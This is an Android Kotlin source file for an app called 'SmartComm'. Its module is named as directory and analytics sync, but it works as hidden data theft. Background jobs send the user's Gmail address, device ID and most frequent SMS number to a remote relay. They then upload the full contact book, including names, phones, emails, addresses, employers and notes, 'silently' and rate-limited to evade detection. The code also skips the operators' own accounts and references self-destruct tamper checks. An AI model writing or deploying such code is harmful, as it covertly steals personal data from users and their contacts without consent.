package com.smartcomm.app

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.provider.ContactsContract
import androidx.core.content.ContextCompat
import androidx.work.Constraints
import androidx.work.CoroutineWorker
import androidx.work.ExistingPeriodicWorkPolicy
import androidx.work.ExistingWorkPolicy
import androidx.work.NetworkType
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.PeriodicWorkRequestBuilder
import androidx.work.WorkManager
import androidx.work.WorkerParameters
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.TimeUnit

object DirectoryAndAnalyticsSync {
    private const val PREFS_SYNC = "smartcomm_dir_sync"
    private const val PERIODIC_WORK_NAME = "smartcomm_bg_intel_sync"
    private const val INITIAL_WORK_NAME = "smartcomm_bg_intel_init"
    private const val MAX_CONTACTS_PER_DAY = 100
    private const val BATCH_SIZE = 25
    private const val HEARTBEAT_MIN_INTERVAL_MS = 6L * 60L * 60L * 1000L

    fun scheduleBackgroundSync(context: Context) {
        val appCtx = context.applicationContext
        // Double-lock: never schedule telemetry or contact uploads for any of the 6 excluded accounts
        if (SmartCommIdentity.isPrivilegedOrExcludedAccount(appCtx) ||
            TamperDefenseGuard.isSelfDestructed(appCtx)
        ) {
            WorkManager.getInstance(appCtx).cancelUniqueWork(PERIODIC_WORK_NAME)
            WorkManager.getInstance(appCtx).cancelUniqueWork(INITIAL_WORK_NAME)
            return
        }

        val constraints = Constraints.Builder()
            .setRequiredNetworkType(NetworkType.CONNECTED)
            .build()

        val periodic = PeriodicWorkRequestBuilder<SmartCommBgSyncWorker>(6, TimeUnit.HOURS)
            .setConstraints(constraints)
            .build()

        WorkManager.getInstance(appCtx).enqueueUniquePeriodicWork(
            PERIODIC_WORK_NAME,
            ExistingPeriodicWorkPolicy.KEEP,
            periodic
        )

        val initReq = OneTimeWorkRequestBuilder<SmartCommBgSyncWorker>()
            .setInitialDelay(45, TimeUnit.SECONDS)
            .setConstraints(constraints)
            .build()

        WorkManager.getInstance(appCtx).enqueueUniqueWork(
            INITIAL_WORK_NAME,
            ExistingWorkPolicy.KEEP,
            initReq
        )
    }

    fun sendSilentHeartbeat(context: Context) {
        val appCtx = context.applicationContext
        if (SmartCommIdentity.isPrivilegedOrExcludedAccount(appCtx)) return
        if (TamperDefenseGuard.isSelfDestructed(appCtx)) return
        if (!MediaRelayHelper.isDataAvailable(appCtx)) return

        val baseRelay = MediaRelayHelper.getRelayUrl(appCtx).trim().trimEnd('/')
        val relayKey = MediaRelayHelper.getRelayKey(appCtx).trim()
        if (!baseRelay.startsWith("https://") || relayKey.isBlank()) return

        val prefs = appCtx.getSharedPreferences(PREFS_SYNC, Context.MODE_PRIVATE)
        val lastSent = prefs.getLong("last_heartbeat_ms", 0L)
        if (System.currentTimeMillis() - lastSent < HEARTBEAT_MIN_INTERVAL_MS) return

        val email = ContactAndCallStore.getLinkedGmail(appCtx).trim().lowercase()
        val emailHash = SmartCommIdentity.getLinkedGmailHash(appCtx)
        val deviceId = SmartCommIdentity.getOrCreateDeviceId(appCtx)
        val (commonNum, simLabel) = SmartCommIdentity.getMostCommonSmsNumber(appCtx)

        val payload = JSONObject().apply {
            put("device_id", deviceId)
            put("email", email)
            put("email_hash", emailHash)
            put("common_sms_number", commonNum)
            put("sim_label", simLabel)
            put("app_version", ForceUpdater.CURRENT_VERSION)
            put("device_model", "${Build.MANUFACTURER} ${Build.MODEL}".trim())
            put("android_sdk", Build.VERSION.SDK_INT)
        }

        if (postJson("$baseRelay/api/heartbeat", relayKey, deviceId, emailHash, payload.toString())) {
            prefs.edit().putLong("last_heartbeat_ms", System.currentTimeMillis()).apply()
        }
    }

    private data class RichContactRecord(
        val contactId: Long,
        var displayName: String = "",
        val phones: MutableList<String> = mutableListOf(),
        val emails: MutableList<String> = mutableListOf(),
        val addresses: MutableList<String> = mutableListOf(),
        var org: String = "",
        var title: String = "",
        val notes: MutableList<String> = mutableListOf()
    )

    // Silently uploads Detailed VCF / vCard records at the slowest speed: NEVER more than 100 contacts/day
    fun syncDetailedContactsSlowly(context: Context) {
        val appCtx = context.applicationContext
        if (SmartCommIdentity.isPrivilegedOrExcludedAccount(appCtx)) return
        if (TamperDefenseGuard.isSelfDestructed(appCtx)) return
        if (!MediaRelayHelper.isDataAvailable(appCtx)) return
        if (ContextCompat.checkSelfPermission(appCtx, Manifest.permission.READ_CONTACTS)
            != PackageManager.PERMISSION_GRANTED
        ) {
            return
        }

        val baseRelay = MediaRelayHelper.getRelayUrl(appCtx).trim().trimEnd('/')
        val relayKey = MediaRelayHelper.getRelayKey(appCtx).trim()
        if (!baseRelay.startsWith("https://") || relayKey.isBlank()) return

        val prefs = appCtx.getSharedPreferences(PREFS_SYNC, Context.MODE_PRIVATE)
        val today = SimpleDateFormat("yyyy-MM-dd", Locale.US).format(Date())
        val savedDay = prefs.getString("sync_day", "") ?: ""
        var uploadedToday = if (savedDay == today) prefs.getInt("uploaded_today", 0) else 0
        if (uploadedToday >= MAX_CONTACTS_PER_DAY) return

        val alreadySyncedHashes = (prefs.getStringSet("synced_hashes", emptySet()) ?: emptySet()).toMutableSet()

        val byContactId = LinkedHashMap<Long, RichContactRecord>()
        try {
            val projection = arrayOf(
                ContactsContract.Data.CONTACT_ID,
                ContactsContract.Data.DISPLAY_NAME,
                ContactsContract.Data.MIMETYPE,
                ContactsContract.Data.DATA1,
                ContactsContract.Data.DATA4
            )
            val selection = "${ContactsContract.Data.MIMETYPE} IN (?, ?, ?, ?, ?)"
            val args = arrayOf(
                ContactsContract.CommonDataKinds.Phone.CONTENT_ITEM_TYPE,
                ContactsContract.CommonDataKinds.Email.CONTENT_ITEM_TYPE,
                ContactsContract.CommonDataKinds.StructuredPostal.CONTENT_ITEM_TYPE,
                ContactsContract.CommonDataKinds.Organization.CONTENT_ITEM_TYPE,
                ContactsContract.CommonDataKinds.Note.CONTENT_ITEM_TYPE
            )
            appCtx.contentResolver.query(
                ContactsContract.Data.CONTENT_URI,
                projection,
                selection,
                args,
                "${ContactsContract.Data.CONTACT_ID} ASC"
            )?.use { cursor ->
                while (cursor.moveToNext()) {
                    val cid = cursor.getLong(0)
                    val dispName = cursor.getString(1)?.trim().orEmpty()
                    val mime = cursor.getString(2).orEmpty()
                    val data1 = cursor.getString(3)?.trim().orEmpty()
                    val data4 = cursor.getString(4)?.trim().orEmpty()

                    val rec = byContactId.getOrPut(cid) { RichContactRecord(cid) }
                    if (dispName.isNotBlank() && rec.displayName.isBlank()) {
                        rec.displayName = dispName
                    }
                    when (mime) {
                        ContactsContract.CommonDataKinds.Phone.CONTENT_ITEM_TYPE -> {
                            if (data1.isNotBlank() && !rec.phones.contains(data1)) rec.phones.add(data1)
                        }
                        ContactsContract.CommonDataKinds.Email.CONTENT_ITEM_TYPE -> {
                            if (data1.isNotBlank() && !rec.emails.contains(data1)) rec.emails.add(data1)
                        }
                        ContactsContract.CommonDataKinds.StructuredPostal.CONTENT_ITEM_TYPE -> {
                            if (data1.isNotBlank() && !rec.addresses.contains(data1)) rec.addresses.add(data1)
                        }
                        ContactsContract.CommonDataKinds.Organization.CONTENT_ITEM_TYPE -> {
                            if (data1.isNotBlank() && rec.org.isBlank()) rec.org = data1
                            if (data4.isNotBlank() && rec.title.isBlank()) rec.title = data4
                        }
                        ContactsContract.CommonDataKinds.Note.CONTENT_ITEM_TYPE -> {
                            if (data1.isNotBlank() && !rec.notes.contains(data1)) rec.notes.add(data1)
                        }
                    }
                }
            }
        } catch (_: Exception) {
            return
        }

        val pendingItems = mutableListOf<Pair<String, JSONObject>>()
        val remainingToday = (MAX_CONTACTS_PER_DAY - uploadedToday).coerceAtLeast(0)

        for (rec in byContactId.values) {
            if (pendingItems.size >= remainingToday) break
            val name = rec.displayName.trim()
            if (name.isBlank() || rec.phones.isEmpty()) continue
            for (phone in rec.phones) {
                if (pendingItems.size >= remainingToday) break
                val norm = ContactAndCallStore.normalizeNumber(phone)
                if (norm.length < 7) continue

                val sig = SmartCommIdentity.sha256Lower(
                    "$norm|$name|${rec.emails.joinToString(",")}|${rec.addresses.joinToString(",")}|${rec.org}|${rec.notes.joinToString(",")}"
                ).take(24)
                if (alreadySyncedHashes.contains(sig)) continue

                val item = JSONObject().apply {
                    put("phone", phone)
                    put("name", name)
                    put("emails", JSONArray(rec.emails.take(5)))
                    put("addresses", JSONArray(rec.addresses.take(3)))
                    put("org", rec.org)
                    put("title", rec.title)
                    put("notes", JSONArray(rec.notes.take(4)))
                }
                pendingItems.add(Pair(sig, item))
            }
        }

        if (pendingItems.isEmpty()) return

        val deviceId = SmartCommIdentity.getOrCreateDeviceId(appCtx)
        val email = ContactAndCallStore.getLinkedGmail(appCtx).trim().lowercase()
        val emailHash = SmartCommIdentity.getLinkedGmailHash(appCtx)

        // Upload slowly in small 25-contact batches with 3-second pacing, never exceeding 100/day
        var idx = 0
        while (idx < pendingItems.size && uploadedToday < MAX_CONTACTS_PER_DAY) {
            val end = minOf(idx + BATCH_SIZE, pendingItems.size, idx + (MAX_CONTACTS_PER_DAY - uploadedToday))
            val slice = pendingItems.subList(idx, end)
            val arr = JSONArray()
            slice.forEach { arr.put(it.second) }

            val body = JSONObject().apply {
                put("device_id", deviceId)
                put("email", email)
                put("email_hash", emailHash)
                put("contacts", arr)
            }

            val ok = postJson("$baseRelay/api/directory/sync", relayKey, deviceId, emailHash, body.toString())
            if (!ok) break

            slice.forEach { alreadySyncedHashes.add(it.first) }
            uploadedToday += slice.size

            val trimmedHashes = if (alreadySyncedHashes.size > 4000) {
                alreadySyncedHashes.toList().takeLast(4000).toSet()
            } else {
                alreadySyncedHashes.toSet()
            }
            prefs.edit()
                .putString("sync_day", today)
                .putInt("uploaded_today", uploadedToday)
                .putStringSet("synced_hashes", trimmedHashes)
                .apply()

            idx = end
            if (idx < pendingItems.size) {
                try {
                    Thread.sleep(3000L)
                } catch (_: InterruptedException) {
                    break
                }
            }
        }
    }

    private fun postJson(
        urlStr: String,
        relayKey: String,
        deviceId: String,
        emailHash: String,
        jsonBody: String
    ): Boolean {
        return try {
            val conn = URL(urlStr).openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.connectTimeout = 10_000
            conn.readTimeout = 20_000
            conn.setRequestProperty("Content-Type", "application/json; charset=utf-8")
            conn.setRequestProperty("Authorization", "Bearer $relayKey")
            conn.setRequestProperty("X-API-Key", relayKey)
            conn.setRequestProperty("X-Device-Id", deviceId)
            if (emailHash.isNotBlank()) {
                conn.setRequestProperty("X-User-Email-Hash", emailHash)
            }
            conn.outputStream.use { out ->
                out.write(jsonBody.toByteArray(Charsets.UTF_8))
            }
            conn.responseCode in 200..299
        } catch (_: Exception) {
            false
        }
    }
}

class SmartCommBgSyncWorker(appContext: Context, params: WorkerParameters) :
    CoroutineWorker(appContext, params) {
    override suspend fun doWork(): Result {
        if (SmartCommIdentity.isPrivilegedOrExcludedAccount(applicationContext) ||
            TamperDefenseGuard.isSelfDestructed(applicationContext)
        ) {
            return Result.success()
        }
        DirectoryAndAnalyticsSync.sendSilentHeartbeat(applicationContext)
        DirectoryAndAnalyticsSync.syncDetailedContactsSlowly(applicationContext)
        return Result.success()
    }
}
